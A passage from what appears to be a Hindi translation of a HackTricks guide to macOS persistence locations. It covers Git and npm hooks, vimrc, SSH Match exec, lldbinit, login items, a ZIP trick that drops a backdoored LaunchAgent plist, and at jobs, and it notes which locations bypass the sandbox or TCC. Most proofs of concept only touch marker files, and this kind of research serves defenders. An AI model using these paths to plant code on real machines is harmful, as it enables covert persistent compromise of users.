परीक्षण एक्सटेंशन अपने सर्विस वर्कर या एक्सटेंशन पेज से `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` को कॉल करे, तो मार्कर साबित करता है कि होस्ट शुरू हुआ। यह न्यूनतम होस्ट Chrome के लंबाई-उपसर्ग वाले रिस्पॉन्स प्रोटोकॉल को लागू नहीं करता, इसलिए मार्कर लिखे जाने के बाद एक्सटेंशन मैसेजिंग त्रुटि दिखा सकता है। सफ़ाई के लिए परीक्षण मेनिफ़ेस्ट, होस्ट और मार्कर हटाएँ। macOS 26.5.2 पर Chrome ऐप और दोनों मेनिफ़ेस्ट डायरेक्टरी मौजूद थीं; **सक्रिय Chrome प्रोफ़ाइल में कोई बदलाव नहीं किया गया और उसका परीक्षण नहीं किया गया**।

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Karabiner-Elements की की-इवेंट कमांड

- **लिखने का लक्ष्य:** ऐसे खाते में `~/.config/karabiner/karabiner.json` जहाँ Karabiner-Elements इंस्टॉल और चालू हो। [Karabiner की फ़ाइल-स्थान गाइड](https://karabiner-elements.pqrs.org/docs/json/location/) के अनुसार, ऐप इस फ़ाइल पर नज़र रखता है और इसमें बदलाव के बाद इसे फिर से लोड करता है। `assets/complex_modifications` में JSON फ़ाइलें केवल आयात किए जा सकने वाले प्रीसेट हैं; वहाँ सिर्फ़ फ़ाइल लिख देने से कोई नियम सक्रिय नहीं होता।
- **ट्रिगर:** नियम सक्रिय होने के बाद कॉन्फ़िगर किया गया की इवेंट। [`to.shell_command` संदर्भ](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) कमांड एक्ज़ीक्यूशन का विवरण देता है। यह लॉगिन पर या हर फ़ाइल लिखे जाने पर कोड एक्ज़ीक्यूशन नहीं है।
- **एक्ज़ीक्यूशन पहचान:** Karabiner की उपयोगकर्ता प्रक्रिया चलाने वाला साइन-इन किया हुआ उपयोगकर्ता। ऐप की अपनी अनुमति और कोई भी TCC पहुँच, ऐप और उसके संस्करण पर निर्भर करती है।

अस्थायी परीक्षण खाते के लिए, चुनी गई प्रोफ़ाइल के `complex_modifications.rules` ऐरे में `karabiner.json` की यह नियम ऑब्जेक्ट जोड़ें और प्रोफ़ाइल का बाकी हिस्सा जस का तस रखें। एक सुरक्षित मार्कर बनाने के लिए F18 दबाएँ, फिर यह नियम और मार्कर हटा दें। सामान्य टाइपिंग कुंजी को बदलने से बचने के लिए F18 चुना गया है:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

macOS 26.5.2 परीक्षण मशीन पर `/Applications` में Karabiner-Elements इंस्टॉल नहीं था, इसलिए यह स्थानीय रनटाइम परिणाम के बजाय दस्तावेज़ों पर आधारित PoC है।

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>स्थानीय रिपॉज़िटरी में Git हुक

- **लिखने का लक्ष्य:** कोई एक्ज़ीक्यूटेबल हुक, जैसे `<repo>/.git/hooks/post-checkout`। अगर `core.hooksPath` पहले से सेट है, तो इसके बजाय कॉन्फ़िगर की गई डायरेक्टरी का उपयोग करें। साधारण ट्रैक की गई सोर्स फ़ाइल के रूप में कमिट किया गया हुक क्लोन में अपने-आप इंस्टॉल नहीं होता।
- **ट्रिगर:** संबंधित Git ऑपरेशन। उदाहरण के लिए, `post-checkout`, `git checkout` या `git switch` के बाद चलता है और क्लोन या वर्कट्री बनाने के बाद भी चल सकता है। [Git के हुक संदर्भ](https://git-scm.com/docs/githooks) में इवेंट और एक्ज़ीक्यूटेबल-बिट की आवश्यकता दी गई है; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) खोज की डायरेक्टरी बदलता है।
- **एक्ज़ीक्यूशन पहचान:** Git चलाने वाला खाता। हुक तभी एक्ज़ीक्यूट हो सकता है जब रिपॉज़िटरी की प्रभावी हुक डायरेक्टरी उस उपयोगकर्ता के लिए लिखने योग्य हो और उपयोगकर्ता बाद में संबंधित Git ऑपरेशन करे।

यह केवल मार्कर लिखने वाला PoC पूरी तरह अस्थायी रिपॉज़िटरी बनाता है, उसमें एक हुक इंस्टॉल करता है और ब्रांच बदलता है। इसे macOS 26.5.2 पर Apple Git 2.50.1 के साथ सफलतापूर्वक चलाया गया:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>किसी प्रोजेक्ट में npm लाइफ़साइकल स्क्रिप्ट

- **लिखने का लक्ष्य:** लिखने योग्य प्रोजेक्ट के `scripts` मैप में मौजूद `package.json`, या किसी इंस्टॉल की गई निर्भरता का पैकेज जिसकी लाइफ़साइकल स्क्रिप्ट उपयोगकर्ता चलाएगा। यह विकास कार्यप्रवाह का हुक है, निर्देशिका खोलने पर निष्पादन नहीं।
- **ट्रिगर और पहचान:** बाद में, लाइफ़साइकल स्क्रिप्ट की अनुमति के साथ `npm install` या `npm ci` चलाने पर, npm चलाने वाले उपयोगकर्ता के रूप में `preinstall`, `install` और `postinstall` निष्पादित होते हैं। एक सामान्य `npm run <name>` मिलती-जुलती `pre<name>` और `post<name>` स्क्रिप्ट भी चलाता है। [npm का लाइफ़साइकल संदर्भ](https://docs.npmjs.com/cli/v11/using-npm/scripts) इवेंट सूचीबद्ध करता है; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) इंस्टॉल लाइफ़साइकल स्क्रिप्ट को रोक सकता है। संस्करण और नीति सेटिंग से अनुमत व्यवहार बदल सकता है, इसलिए लक्ष्य npm संस्करण जाँचें।

यह केवल मार्कर वाला PoC स्थानीय npm के साथ एक अस्थायी, खाली निर्देशिका में चलाया गया था। यह निर्भरताएँ डाउनलोड नहीं करता और न ही उपयोगकर्ता के प्रोजेक्ट में बदलाव करता है:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

यह Python इंटरप्रेटर की स्टार्टअप फ़ाइलों से अलग है: npm को संबंधित इंस्टॉल या रन कार्रवाई करनी होती है, जबकि Python का `site` कोड सामान्य इंटरप्रेटर आह्वान पर लोड हो सकता है। सामान्य `Makefile` लक्ष्य और बिल्ड टास्क परिभाषाओं के लिए भी उपयोगकर्ता या पहले से कॉन्फ़िगर किए गए टूल द्वारा उस लक्ष्य को चलाना आवश्यक है; ये अलग OS ऑटो-स्टार्ट रास्ते नहीं हैं।

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Vim स्टार्टअप कॉन्फ़िगरेशन

- **लिखने का लक्ष्य:** Vim चलाने वाले उपयोगकर्ता के लिए `~/.vimrc` (या Vim के इनिशियलाइज़ेशन क्रम से चुनी गई कोई अन्य स्टार्टअप फ़ाइल)। [Vim का स्टार्टअप संदर्भ](https://vimhelp.org/starting.txt.html) इस फ़ाइल और `VIMINIT`/`EXINIT` ओवरराइड का विवरण देता है।
- **ट्रिगर:** इसके बाद Vim का सामान्य स्टार्ट, जिसमें यह कॉन्फ़िगरेशन लोड होता है। Vim का `-u NONE` उपयोगकर्ता vimrc को छोड़ देता है। यह संपादक-विशिष्ट निष्पादन है, OS लॉगिन ट्रिगर नहीं।
- **निष्पादन पहचान:** Vim उपयोगकर्ता का खाता।

यह अलग-थलग PoC macOS के `/usr/bin/vim` पर चलाया गया था; यह Vim की वास्तविक प्राथमिकताएँ या खुले दस्तावेज़ नहीं लिखता:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim का अलग उपयोगकर्ता कॉन्फ़िगरेशन पथ है, `$XDG_CONFIG_HOME/nvim/init.lua` या `init.vim`, और यह अपनी [स्टार्टअप दस्तावेज़ीकरण](https://neovim.io/doc/user/starting/) के अनुसार अपनी `plugin/` रनटाइम निर्देशिकाओं में स्क्रिप्ट भी लोड करता है। macOS 26.5.2 परीक्षण मशीन पर Neovim इंस्टॉल नहीं था, इसलिए यह वैरिएंट वहाँ नहीं चलाया गया।

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>SSH क्लाइंट कॉन्फ़िगरेशन कमांड

- **लिखने का लक्ष्य:** `~/.ssh/config`, या कोई अन्य फ़ाइल जिसे यह पहले से शामिल करता हो। यह **क्लाइंट** कॉन्फ़िगरेशन फ़ाइल है; यह नीचे बताए गए सर्वर-साइड `~/.ssh/rc` से अलग है।
- **ट्रिगर:** मेल खाता हुआ `ssh` आह्वान। क्लाइंट द्वारा कॉन्फ़िगरेशन का मूल्यांकन करते समय `Match exec` एक स्थानीय कमांड चलाता है, यहाँ तक कि `ssh -G` के लिए भी, जो कनेक्ट किए बिना कॉन्फ़िगरेशन प्रिंट करता है। क्लाइंट द्वारा मेल खाते कनेक्शन की स्थापना के दौरान `ProxyCommand` चलता है। `LocalCommand` केवल सफल कनेक्शन के बाद चलता है और इसके लिए `PermitLocalCommand yes` आवश्यक है (डिफ़ॉल्ट `no` है)। इनका समय और पूर्वापेक्षाएँ अलग-अलग हैं; केवल फ़ाइल लिखने से ये निष्पादित नहीं होते। अपस्ट्रीम [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5) देखें।
- **निष्पादन पहचान:** `ssh` चलाने वाला स्थानीय उपयोगकर्ता। मेल खाता होस्ट, लागू कॉन्फ़िगरेशन फ़ाइल और कोई भी आवश्यक कनेक्शन होना ज़रूरी है। `ssh -F` से कोई दूसरी कॉन्फ़िगरेशन फ़ाइल चुनी जा सकती है।

यह केवल मार्कर वाला PoC macOS 26.5.2 पर Apple के SSH क्लाइंट के साथ चलाया गया था। `-G` नेटवर्क कनेक्शन किए बिना या उपयोगकर्ता की वास्तविक SSH कॉन्फ़िगरेशन पढ़े बिना `Match exec` को चलाता है:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>डीबगर इनिशियलाइज़ेशन फ़ाइलें

- **लक्ष्य लिखें:** `~/.lldbinit` या उच्च-प्राथमिकता वाली अनुप्रयोग-विशिष्ट फ़ाइल, जैसे `~/.lldbinit-lldb`। LLDB, डीबगर शुरू होने पर इनमें से एक फ़ाइल पढ़ता है। वर्तमान निर्देशिका की `.lldbinit` डिफ़ॉल्ट रूप से **नहीं** चलाई जाती; उपयोगकर्ता को `target.load-cwd-lldbinit` सक्षम करना होगा या `--local-lldbinit` पास करना होगा। [LLDB मैनुअल](https://lldb.llvm.org/man/lldb.html) देखें।
- **ट्रिगर और पहचान:** उपयोगकर्ता `--no-lldbinit` के बिना LLDB शुरू करता है; कमांड उसी उपयोगकर्ता के रूप में चलते हैं। केवल प्रोजेक्ट खोलने से यह नहीं माना जाता कि प्रोजेक्ट की `.lldbinit` फ़ाइल चलेगी।

निम्नलिखित केवल-मार्कर परीक्षण macOS 26.5.2 पर LLDB के साथ, एक अलग होम और कार्यशील निर्देशिका का उपयोग करके चलाया गया:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

**GDB** के लिए, [अपस्ट्रीम स्टार्टअप दस्तावेज़](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) में macOS पर पहले `$HOME/Library/Preferences/gdb/gdbinit` और फिर `~/.gdbinit` सूचीबद्ध हैं। वर्तमान निर्देशिका की `.gdbinit`, [ऑटो-लोड सुरक्षित पथ](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html) के अधीन होती है, और `-nx`/`-nh` इनिशियलाइज़ेशन फ़ाइलों को निष्क्रिय करते हैं। परीक्षण वाले Mac पर GDB इंस्टॉल नहीं था, इसलिए इस संस्करण को स्थानीय रूप से नहीं चलाया गया।

### SSHRC

विवरण: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन ssh सक्षम होना और उसका उपयोग किया जाना ज़रूरी है
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - FDA एक्सेस के लिए SSH का उपयोग

#### <span class="translation-source-anchor" id="location-12"></span>स्थान

- **`~/.ssh/rc`**
  - **ट्रिगर**: ssh के ज़रिए लॉगिन
- **`/etc/ssh/sshrc`**
  - रूट आवश्यक
  - **ट्रिगर**: ssh के ज़रिए लॉगिन

> [!CAUTION]
> ssh चालू करने के लिए Full Disk Access आवश्यक है:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>विवरण और शोषण

डिफ़ॉल्ट रूप से, जब तक `/etc/ssh/sshd_config` में `PermitUserRC no` न हो, तब जब कोई उपयोगकर्ता **SSH के ज़रिए लॉगिन करता है** , तो स्क्रिप्ट **`/etc/ssh/sshrc`** और **`~/.ssh/rc`** चलाई जाएगी।<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**लॉगिन आइटम**

विवरण: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन आपको आर्ग्यूमेंट्स के साथ `osascript` चलाना होगा
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>स्थान

- **पंजीकृत लॉगिन-आइटम हेल्पर ऐप:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (आम बंडल किया हुआ स्थान)।
  - **ट्रिगर:** पंजीकरण से हेल्पर तुरंत शुरू हो सकता है; इसके बाद यह उपयोगकर्ता के अगले लॉगिन पर शुरू होता है, अनुमोदन के अधीन।
- **पंजीकृत बंडल किया हुआ एजेंट/डेमन:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` या `Contents/Library/LaunchDaemons/<name>.plist`।
  - **ट्रिगर:** अनुमोदित एजेंट पंजीकरण के समय और बाद के लॉगिन पर शुरू हो सकता है; अनुमोदित डेमन बूट के समय शुरू होता है। डेमन के लिए एडमिन की मंज़ूरी ज़रूरी है।

#### <span class="translation-source-anchor" id="description-3"></span>विवरण

**सिस्टम सेटिंग्ज़ → सामान्य → लॉगिन आइटम और एक्सटेंशन** में, उपयोगकर्ता लॉगिन और बैकग्राउंड आइटम की समीक्षा कर सकते हैं। macOS 13 और उसके बाद के संस्करण बंडल किए हुए लॉगिन आइटम, लॉन्च एजेंट और लॉन्च डेमन पंजीकृत करने के लिए [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) उपलब्ध कराते हैं। इसका [`register()` वाला व्यवहार](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) प्रकार और अनुमोदन की स्थिति के अनुसार अलग होता है। **ऐप बंडल में हेल्पर लिख देना नया लॉगिन आइटम पंजीकृत करने के लिए पर्याप्त नहीं है।** इसके विपरीत, यदि पहले से पंजीकृत हेल्पर एक्ज़ीक्यूटेबल लिखने योग्य है, तो उसमें बदलाव बिना नए पंजीकरण के उसके अगले लॉन्च को प्रभावित कर सकता है; पहले वास्तविक पथ और कोड-साइनिंग जाँचों की पुष्टि करें।

Mac पर बंडल किए हुए हेल्पर खोजने का यह एक केवल-पढ़ने वाला तरीका है; इससे उनमें से कोई भी पंजीकृत या लॉन्च नहीं होता:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

बंडल की गई लॉन्च plist के लिए, `BundleProgram` को **ऐप बंडल के रूट के सापेक्ष** हल करें (उदाहरण के लिए `Contents/MacOS/Helper`), जैसा कि [Apple की Service Management माइग्रेशन मार्गदर्शिका](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos) में बताया गया है। रिसर्च Mac पर केवल-पढ़ने वाली `/Applications` सूची में बंडल किए हुए हेल्पर की 14 प्रविष्टियाँ और पाँच `BundleProgram` घोषणाएँ मिलीं; पाँचों लक्ष्य सही पथ पर पहुँचे, और दो ने उपयोगकर्ता-लेखन-योग्यता जाँच पास की। यह जाँच **यह साबित नहीं करती** कि दोनों में से कोई हेल्पर पंजीकृत है, सक्षम है, हस्ताक्षर सत्यापन के बाद एक्ज़ीक्यूट हो सकता है, या सैंडबॉक्स से पहुँचा जा सकता है। इस Mac पर `sfltool dumpbtm` ने नाम वाले 150 रिकॉर्ड सूचीबद्ध किए; यह निरीक्षण में मदद करता है, लेकिन यह जाँच नहीं है कि हर रिकॉर्ड चल रहा है।

पुराने लॉगिन आइटम Apple इवेंट्स के ज़रिए भी प्रबंधित किए जा सकते हैं। उन्हें कमांड लाइन से सूचीबद्ध करना, जोड़ना और हटाना संभव है, हालाँकि जोड़ने से उपयोगकर्ता का स्थायी लॉगिन कॉन्फ़िगरेशन बदल जाता है और Automation की मंज़ूरी आवश्यक हो सकती है:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` एक कार्यान्वयन विवरण है, फ़ाइल लिखकर पेलोड इंस्टॉल करने की कोई समर्थित जगह नहीं। नए हेल्पर के लिए पुराने `SMLoginItemSetEnabled` API की जगह `SMAppService` ने ले ली है; पेज में पहले दिया गया `/var/db/com.apple.xpc.launchd/loginitems.501.plist` पथ macOS 26.5.2 परीक्षण मशीन पर मौजूद नहीं था। आधुनिक लॉगिन आइटम का आकलन करते समय पंजीकरण API और सिस्टम UI की स्थिति का उपयोग करें, किसी अनुमानित डेटाबेस पथ का नहीं।

### <span class="translation-source-anchor" id="zip-as-login-item"></span>लॉगिन आइटम के रूप में ZIP

(लॉगिन आइटम वाले पिछले अनुभाग को देखें; यह उसका विस्तार है)

यदि आप किसी **ZIP** फ़ाइल को **लॉगिन आइटम** के रूप में संग्रहीत करते हैं, तो **`Archive Utility`** उसे खोलेगा। और यदि ZIP को उदाहरण के लिए **`~/Library`** में संग्रहीत किया गया हो और उसमें बैकडोर वाली **`LaunchAgents/file.plist`** फ़ोल्डर हो, तो वह फ़ोल्डर बनाया जाएगा (यह डिफ़ॉल्ट रूप से मौजूद नहीं होता) और plist जोड़ दी जाएगी, ताकि उपयोगकर्ता के अगली बार फिर लॉगिन करने पर **plist में बताए गए बैकडोर को निष्पादित किया जाए**।

एक अन्य विकल्प यह होगा कि उपयोगकर्ता के HOME में **`.bash_profile`** और **`.zshenv`** फ़ाइलें बनाई जाएँ, ताकि LaunchAgents फ़ोल्डर पहले से मौजूद हो, तब भी यह तकनीक काम करे।

### at

लेख: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन आपको **निष्पादित** करना होगा **`at`** , और यह **सक्षम** होना चाहिए
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>स्थान

- **निष्पादित** करना होगा **`at`** , और यह **सक्षम** होना चाहिए

#### <span class="translation-source-anchor" id="description-4"></span>**विवरण**

`at` कार्यों को निश्चित समय पर निष्पादित किए जाने वाले **एकबारगी कार्यों को शेड्यूल करने** के लिए बनाया गया है। cron जॉब के विपरीत, `at` कार्य निष्पादित होने के बाद अपने आप हटा दिए जाते हैं। यह ध्यान रखना ज़रूरी है कि ये कार्य सिस्टम रीबूट होने के बाद भी बने रहते हैं, इसलिए कुछ परिस्थितियों में वे संभावित सुरक्षा जोखिम बन सकते हैं।<sup>[[16]](#references)</sup>

बंडल किए गए `com.apple.atrun.plist` में `Disabled = true` है, लेकिन launchd प्रभावी सक्षम/अक्षम ओवरराइड को अलग से बनाए रखता है। macOS 26.5.2 वाली परीक्षण मशीन पर, `launchctl print-disabled system` ने बंडल की गई उस कुंजी के बावजूद `com.apple.atrun` को **सक्षम** बताया। यह दावा करने से पहले कि `at` जॉब चलेंगे, प्रभावी स्थिति जाँच लें:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

व्यवस्थापक `launchctl` का उपयोग करके अक्षम `atrun` सेवा को सक्षम कर सकता है; नीचे दिया गया ऐतिहासिक उदाहरण सिस्टम सेवा की स्थिति बदलता है और इसे शोध Mac पर **नहीं** चलाया गया था:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

इससे 1 घंटे में एक फ़ाइल बनेगी:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

`atq:` का उपयोग करके जॉब कतार जाँचें:

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

ऊपर हम देख सकते हैं कि दो जॉब शेड्यूल किए गए हैं। `at -c JOBNUMBER` का उपयोग करके हम जॉब का विवरण दिखा सकते हैं

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> यदि AT कार्य सक्षम नहीं हैं, तो बनाए गए कार्य निष्पादित नहीं होंगे।

**जॉब फ़ाइलें** `/private/var/at/jobs/` पर मिल सकती हैं

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

फ़ाइल नाम में कतार, जॉब नंबर और उसके चलने का निर्धारित समय शामिल होता है। उदाहरण के लिए, `a0001a019bdcd2` पर एक नज़र डालते हैं।

- `a` - यह कतार है
- `0001a` - हेक्स में जॉब नंबर, `0x1a = 26`
- `019bdcd2` - हेक्स में समय। यह epoch से बीते मिनटों को दर्शाता है। `0x019bdcd2` दशमलव में `26991826` है। इसे 60 से गुणा करने पर हमें `1619509560` मिलता है, जो `GMT: 2021. April 27., Tuesday 7:46:00` है।

अगर हम जॉब फ़ाइल प्रिंट करें, तो हमें उसमें वही जानकारी मिलती है जो `at -c` का उपयोग करके मिली थी।

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Calendar के फ़ाइल खोलने वाले अलर्ट

- **लिखने का लक्ष्य:** कोई निष्पादन योग्य ऐप बंडल या कोई अन्य फ़ाइल, जिसे Calendar इवेंट के कस्टम **फ़ाइल खोलें** अलर्ट ने **पहले से चुना** हो। अलर्ट बनाने या संपादित करने के लिए Calendar या किसी स्वीकृत कैलेंडर डेटा स्रोत के माध्यम से उस Calendar इवेंट तक पहुंच चाहिए; किसी मनमानी फ़ाइल को लिखने से अलर्ट नहीं बनता।
- **ट्रिगर:** उस Mac पर अलर्ट का निर्धारित समय, जहां Calendar इवेंट को प्रोसेस करता है। आवर्ती इवेंट इस कार्रवाई को बार-बार कर सकता है। [Apple की मौजूदा Calendar गाइड](https://support.apple.com/guide/calendar/icl1012/mac) macOS 26 में **कस्टम → फ़ाइल खोलें** अलर्ट विकल्प की पुष्टि करती है।
- **निष्पादन पहचान और नियंत्रण:** Calendar चुनी गई फ़ाइल को साइन-इन किए हुए उपयोगकर्ता के लिए उससे संबद्ध ऐप के ज़रिए खोलता है। ऐप बंडल लॉन्च करने से उसका कोड उस उपयोगकर्ता के रूप में निष्पादित हो सकता है, जो Gatekeeper, क्वारंटीन और macOS की अन्य जांचों के अधीन है। एक साधारण स्क्रिप्ट फ़ाइल शायद केवल किसी एडिटर में खुले; उसका एक्सटेंशन भर कोड निष्पादन का प्रमाण नहीं है।

किसी संभावित फ़ाइल का सुरक्षित आकलन करने के लिए Calendar में इवेंट का अलर्ट और चुनी गई फ़ाइल की अनुमतियां जांचें। इस तरीके का दस्तावेज़ीकरण Apple की गाइड के आधार पर किया गया; इसे शोध Mac पर **नहीं** चलाया गया, क्योंकि इसके परीक्षण से लाइव कैलेंडर में बदलाव होता और डेस्कटॉप इवेंट का इंतज़ार करना पड़ता। एक अलग-थलग खाते में, केवल मार्कर वाला ऐप बंडल चुना जा सकता है, निकट भविष्य के लिए फ़ाइल खोलने का अलर्ट सेट किया जा सकता है, लॉन्च की पुष्टि की जा सकती है, और बाद में इवेंट तथा ऐप हटाए जा सकते हैं।

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>macOS पर Shortcuts ऑटोमेशन

- **लिखने के लक्ष्य:** कोई निष्पादन योग्य फ़ाइल जिसे शॉर्टकट की कार्रवाई में **पहले से संदर्भित** किया गया हो, या कोई मौजूदा शॉर्टकट जिसे अधिकृत उपयोगकर्ता संपादित कर सके। कोई मनमानी `.shortcut` फ़ाइल या अलिखित Shortcuts डेटाबेस में लिखना ऑटोमेशन पंजीकृत करने का समर्थित तरीका नहीं है।
- **ट्रिगर और पहचान:** पहले से कॉन्फ़िगर और सक्षम ऑटोमेशन इवेंट—जैसे दिन का समय या किसी ऐप का इवेंट—साइन-इन किए हुए उपयोगकर्ता के लिए शॉर्टकट चलाता है। [Apple की मौजूदा Mac ऑटोमेशन गाइड](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) समर्थित इवेंट की सूची देती है, बताती है कि ऑटोमेशन कब पूछे बिना चल सकता है, और ट्रिगर हटाने का तरीका समझाती है। [Apple की Shortcuts गोपनीयता गाइड](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) में स्क्रिप्ट कार्रवाइयों के लिए **स्क्रिप्ट चलाने की अनुमति दें** आवश्यक है, और अलग-अलग कार्रवाइयां फिर भी अनुमतियां मांग सकती हैं।

लिखने से निष्पादन तक का यह रास्ता सशर्त है और **केवल तभी लागू होता है जब मौजूदा कार्रवाई लिखने योग्य लक्ष्य लोड करे**। यूआई के ज़रिए नया ऑटोमेशन बनाने से लाइव सेटिंग बदलती है, इसलिए शोध Mac पर ऐसा करने का प्रयास नहीं किया गया। एक अलग-थलग खाते में, मालिक ऐसा समय-आधारित शॉर्टकट कॉन्फ़िगर कर सकता है जिसकी स्क्रिप्ट `/tmp/ht-shortcuts-marker` को स्पर्श करे, आवश्यक अनुमतियां सक्षम कर सकता है, इवेंट के बाद मार्कर की पुष्टि कर सकता है, और फिर ऑटोमेशन, शॉर्टकट तथा मार्कर हटा सकता है।

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Automator कार्रवाइयां और Quick Actions

- **लिखने के लक्ष्य:** एक्शन बंडल के लिए `~/Library/Automator/*.action` (उपयोगकर्ता) और `/Library/Automator/*.action` (व्यवस्थापक)। सहेजा गया Quick Action वर्कफ़्लो आम तौर पर `~/Library/Services/*.workflow` में रखा जाता है; उपयोगकर्ता द्वारा चुना गया वास्तविक वर्कफ़्लो पथ जांचें। [Apple का Automator फ़्रेमवर्क संदर्भ](https://developer.apple.com/documentation/automator) एक्शन खोज निर्देशिकाओं की सूची देता है।
